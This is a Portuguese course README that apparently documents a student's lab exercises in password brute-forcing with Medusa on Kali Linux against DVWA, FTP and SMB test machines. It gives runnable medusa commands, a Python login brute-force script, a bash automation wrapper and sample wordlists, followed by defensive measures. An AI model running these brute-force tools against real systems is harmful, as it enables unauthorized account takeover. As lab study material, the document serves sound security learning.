
# Simulação de Ataques de Brute Force com Medusa e Kali Linux  
*Autor: Álisson Fonsêca*  

---

## 📘 Introdução
Este README documenta tudo o que aprendi ao realizar simulações de ataques de força bruta utilizando **Medusa** no **Kali Linux**.  
O foco foi compreender **conceitos, metodologias, riscos e defesas**, não cometer crimes digitais.  
O ambiente utilizado foi **controlado**, com máquinas vulneráveis como **DVWA e Metasploitable 2**, serviços locais de teste (FTP e SMB) e outros exemplos seguros.

---

## ⚠️ Aviso Importante
Este conteúdo é **exclusivamente educacional**, realizado em laboratório.  
Não execute nenhuma técnica deste documento em ambientes reais ou sistemas sem autorização formal.

---

# 🧩 Estrutura Geral do Laboratório

```
+------------------+               +---------------------------+
| Kali Linux       |  Ataques      | Máquina Alvo (DVWA / FTP) |
| Medusa / Nmap    | ------------> | Usuários de Teste         |
+------------------+               +---------------------------+
```

---

# 🎯 Objetivos dos Testes
- Entender como funciona um ataque de força bruta.  
- Estudar vulnerabilidades comuns em serviços como **FTP, SMB e DVWA**.  
- Aprender a configurar wordlists e automatizar tarefas.  
- Avaliar contramedidas: limites de login, captchas, bloqueios de IP etc.

---

# 🔧 Instalação e Configuração

## ✔️ Confirmar se o Medusa está instalado
```
sudo apt install medusa -y
```

## ✔️ Criar um ambiente de testes
Wordlist simples (exemplo educativo):

```
echo -e "admin
123456
testepass
senha123
qwerty" > wordlist.txt
```

Usuários fictícios:
```
echo -e "admin
teste
user" > users.txt
```

---

# 🕵️ Teste 1 — Brute Force em Serviço **FTP**

## ▶️ Escaneando a porta FTP
```
nmap -p 21 -sV 192.168.1.50
```

## ▶️ Ataque educacional com Medusa
```
medusa -h 192.168.1.50 -u admin -P wordlist.txt -M ftp
```

### 📌 Interpretação do resultado
O Medusa retorna tentativas e destaca quando uma combinação válida é encontrada.

---

# 🧪 Teste 2 — Brute Force no **DVWA (Login Form)**

### Configuração:
- DVWA em modo **Low Security**.  
- Usuário padrão: `admin`

### ▶️ Acessar DVWA
```
http://192.168.1.60/dvwa/login.php
```

### ▶️ Exemplo de script Python (educacional) para requests

```python
import requests

url = "http://192.168.1.60/dvwa/login.php"
wordlist = ["123456", "admin", "password", "teste123"]

for pwd in wordlist:
    data = {"username": "admin", "password": pwd, "Login": "Login"}
    r = requests.post(url, data=data)
    if "Login failed" not in r.text:
        print(f"[+] Senha encontrada: {pwd}")
        break
```

---

# 📁 Teste 3 — Brute Force em Serviço **SMB**

## ▶️ Verificando se o serviço SMB responde
```
nmap --script smb-os-discovery -p 445 192.168.1.70
```

## ▶️ Tentativa com Medusa
```
medusa -h 192.168.1.70 -U users.txt -P wordlist.txt -M smbnt
```

---

# 🧰 Automação com Script Bash

```bash
#!/bin/bash

TARGET=$1
WORDLIST="wordlist.txt"
USER="admin"

echo "Iniciando brute-force contra FTP..."
medusa -h $TARGET -u $USER -P $WORDLIST -M ftp
```

Salvar como:
```
bruteforce.sh
chmod +x bruteforce.sh
```

---

# 🖼️ Imagens / Diagramas do Processo

Como não é recomendado inserir imagens reais de sistemas vulneráveis, utilizei diagramas ilustrativos:

### 🔹 Fluxo do Ataque  
```
[Medusa] --> [Serviço] --> (Resposta) --> [Medusa Analisa]
```

### 🔹 Processo de Tentativas
```
admin : 123456  ❌
admin : qwerty   ❌
admin : senha123 ✔️
```

---

# 🔐 Boas Práticas e Defesa
Após entender os ataques, estudei formas de proteção:

- Usar **senhas fortes** e políticas de expiração.
- Implementar **fail2ban**.
- Ativar **CAPTCHA** em sistemas web.
- Utilizar **bloqueio progressivo** após tentativas consecutivas.
- Monitorar logs de autenticação.
- Evitar expor serviços como FTP e SMB publicamente.

---

# 📚 Conclusão
Neste estudo aprendi, na prática:

- Como funciona um ataque de brute force.  
- Como o Medusa automatiza tentativas de senha.  
- Como serviços diferentes reagem a esses testes.  
- Quais as principais defesas para impedir esse tipo de ataque.

O exercício aumentou minha compreensão sobre segurança ofensiva e reforçou a importância de práticas de segurança robustas.

---

# 📦 Arquivos

Este README inclui:
- Exemplos de **wordlists**
- Exemplos de **scripts**
- Estruturas de ataque
- Fluxos visuais ilustrativos

---

Autor: **Álisson Fonsêca**  
Curso: **DIO - Santander - Cibersegurança 2025**
